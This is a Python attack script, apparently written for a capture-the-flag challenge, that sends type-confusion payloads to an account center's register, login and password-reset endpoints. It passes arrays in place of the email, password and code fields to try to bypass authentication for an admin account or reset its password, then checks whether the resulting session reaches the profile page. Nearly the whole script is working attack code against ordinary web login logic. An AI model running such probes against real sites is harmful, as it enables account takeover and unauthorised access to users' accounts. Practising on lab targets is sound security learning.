"""Type-confusion probes against 账号中心 (arrays in register/login/reset)."""

from __future__ import annotations

import re
import secrets
import sys
import time
import urllib.error
import urllib.parse
import urllib.request

BASE = "http://80-ebf9af88-e824-459d-89c7-b5b4757bdcb8.challenge.ctfplus.cn"


def raw_post(path: str, data: str, cookie: str = "") -> tuple[int, str, str]:
    last = None
    for _ in range(6):
        req = urllib.request.Request(BASE + path, data=data.encode(), method="POST")
        req.add_header("Content-Type", "application/x-www-form-urlencoded")
        req.add_header("User-Agent", "Mozilla/5.0")
        if cookie:
            req.add_header("Cookie", cookie)
        try:
            with urllib.request.urlopen(req, timeout=20) as resp:
                jar = "; ".join(h.split(";")[0] for h in (resp.headers.get_all("Set-Cookie") or []))
                return resp.status, resp.read().decode("utf-8", "replace"), jar
        except urllib.error.HTTPError as exc:
            return exc.code, exc.read().decode("utf-8", "replace"), ""
        except Exception as exc:  # connection reset -> wait for the instance
            last = exc
            time.sleep(3)
    return -1, f"unreachable: {last}", ""


def msg(body: str) -> str:
    hits = re.findall(r'<p class="msg[^"]*">(.*?)</p>', body, re.S) or re.findall(r"<h1>(.*?)</h1>", body, re.S)
    return " / ".join(re.sub(r"\s+", " ", h).strip() for h in hits)[:180]


cases = [
    ("register dup", "email=admin@account.local&password=Pw123456!"),
    ("register email[]", "email[]=admin@account.local&email[]=x@y.z&password=Pw123456!"),
    ("login email[]", "email[]=admin@account.local&email[]=x@y.z&password=Pw123456!"),
    ("login pw[]", "email=admin@account.local&password[]=Pw123456!"),
    ("login both[]", "email[]=admin@account.local&password[]=Pw123456!"),
    ("reset email[]", "email[]=admin@account.local&code[]=1&password=Hacked123!"),
]

for label, data in cases:
    status, body, jar = raw_post("/register" if label.startswith("register") else "/login" if label.startswith("login") else "/reset", data)
    print(f"{label:16} {status} {msg(body)}")
    if jar and "PHPSESSID" in jar and status in (200, 302):
        prof = raw_post("/profile", "", jar)  # POST won't work; do GET below
        req = urllib.request.Request(BASE + "/profile")
        req.add_header("Cookie", jar)
        try:
            with urllib.request.urlopen(req, timeout=15) as r:
                print(f"{'':16} profile -> {msg(r.read().decode('utf-8','replace'))}")
        except Exception as exc:
            print(f"{'':16} profile err {exc}")
